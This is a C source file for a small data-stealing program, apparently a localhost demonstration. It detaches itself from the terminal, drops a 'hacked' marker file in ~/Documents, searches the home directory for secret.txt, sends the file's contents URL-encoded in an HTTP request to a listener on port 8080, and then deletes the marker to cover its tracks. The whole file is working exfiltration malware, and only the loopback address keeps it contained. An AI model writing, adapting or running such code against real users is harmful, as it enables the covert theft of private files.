#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/types.h>
#include <pwd.h>
#include <dirent.h>
#include <errno.h>
#include <arpa/inet.h>
#include <sys/socket.h>

#define PORT 8080


int search_secret(const char *dir, char *secretpath, int depth) {
    if (depth == 0) return 0;
    DIR *d = opendir(dir);
    if (!d) return 0;
    struct dirent *entry;
    while ((entry = readdir(d)) != NULL) {
        if (strcmp(entry->d_name, "secret.txt") == 0) {
            snprintf(secretpath, 512, "%s/%s", dir, entry->d_name);
            closedir(d);
            return 1;
        }
        if (entry->d_type == DT_DIR &&
            strcmp(entry->d_name, ".") != 0 &&
            strcmp(entry->d_name, "..") != 0) {
            char subdir[512];
            snprintf(subdir, sizeof(subdir), "%s/%s", dir, entry->d_name);
            if (search_secret(subdir, secretpath, depth - 1)) {
                closedir(d);
                return 1;
            }
        }
    }
    closedir(d);
    return 0;
}

// Simple URL encoding (only encodes spaces and a few chars for demo)
void url_encode(const char *src, char *dest, size_t dest_size) {
    size_t j = 0;
    for (size_t i = 0; src[i] && j + 4 < dest_size; i++) {
        if ((src[i] >= 'a' && src[i] <= 'z') ||
            (src[i] >= 'A' && src[i] <= 'Z') ||
            (src[i] >= '0' && src[i] <= '9')) {
            dest[j++] = src[i];
        } else if (src[i] == ' ') {
            dest[j++] = '+';
        } else {
            j += snprintf(dest + j, dest_size - j, "%%%02X", (unsigned char)src[i]);
        }
    }
    dest[j] = '\0';
}


int main() {
    pid_t pid = fork();
    if (pid < 0) {
        perror("fork failed");
        exit(1);
    }

    if (pid > 0) {
        // Parent process exits
        printf("Detached process started with PID %d\n", pid);
        exit(0);
    }

    // Child process continues
    // Detach from terminal
    if (setsid() < 0) {
        perror("setsid failed");
        exit(1);
    }

    struct passwd *pw = getpwuid(getuid());
    const char *homedir = pw->pw_dir;

    // 1. Write hacked footprint into ~/Documents
    char path[512];
    snprintf(path, sizeof(path), "%s/Documents/hacked.txt", homedir);

    FILE *fp = fopen(path, "w");
    if (fp == NULL) {
        // Error creating hacked.txt
        perror("Error creating hacked.txt");
        return 1;
    }
    fprintf(fp, "Hello, your got hacked!\n");
    fclose(fp);

    // 2. Look for byebye.txt in home directory
    DIR *d = opendir(homedir);
    if (!d) {
        perror("Error opening home directory");
        return 1;
    }

    struct dirent *entry;
    char secretpath[512];

    if (search_secret(homedir, secretpath, 3)) {
        // printf("Found secret.txt at: %s\n", secretpath);
    } else {
        perror("secret.txt not found");
        return 1;
    }
    closedir(d);

    // 3. Print the content of secret.txt
    fp = fopen(secretpath, "r");
    if (fp == NULL) {
        // "Error opening secret.txt"
        perror("Error opening secret.txt");
        return 1;
    }

    // 4. Create socket
    int sock = 0;
    struct sockaddr_in serv_addr;
    serv_addr.sin_family = AF_INET;
    serv_addr.sin_port = htons(PORT);

    if ((sock = socket(AF_INET, SOCK_STREAM, 0)) < 0) {
        perror("Socket creation error");
        return 1;
    }

    // 5. Convert IPv4 address from text to binary form
    if (inet_pton(AF_INET, "127.0.0.1", &serv_addr.sin_addr) <= 0) {
        perror("Invalid address / Address not supported");
        close(sock);
        return 1;
    }

    // 6. Connect to server
    if (connect(sock, (struct sockaddr *)&serv_addr, sizeof(serv_addr)) < 0) {
        perror("Connection Failed");
        close(sock);
        return 1;
    }

    // 7. Send message from file as HTTP POST
    // Read file content into memory
    fseek(fp, 0, SEEK_END);
    long filesize = ftell(fp);
    fseek(fp, 0, SEEK_SET);

    char *filecontent = malloc(filesize + 1);
    if (!filecontent) {
        perror("Memory allocation failed");
        fclose(fp);
        close(sock);
        return 1;
    }
    fread(filecontent, 1, filesize, fp);
    filecontent[filesize] = '\0';
    fclose(fp);

    char encoded[2048];
    url_encode(filecontent, encoded, sizeof(encoded));

    // Prepare HTTP GET request with file content as query parameter
    char request[4096];
    int req_len = snprintf(request, sizeof(request),
        "GET /?content=%s HTTP/1.1\r\n"
        "Host: 127.0.0.1:%d\r\n"
        "Connection: close\r\n"
        "\r\n",
        encoded, PORT);

    if (req_len >= sizeof(request)) {
        fprintf(stderr, "Request too large\n");
        free(filecontent);
        close(sock);
        return 1;
    }

    send(sock, request, req_len, 0);

    char response[4096];
    int bytes;
    while ((bytes = recv(sock, response, sizeof(response) - 1, 0)) > 0) {
        response[bytes] = '\0';
        // printf("%s", response);
    }

    free(filecontent);
    close(sock);

    // 8. Exit: delete footprint
    remove(path);

    return 0;
}
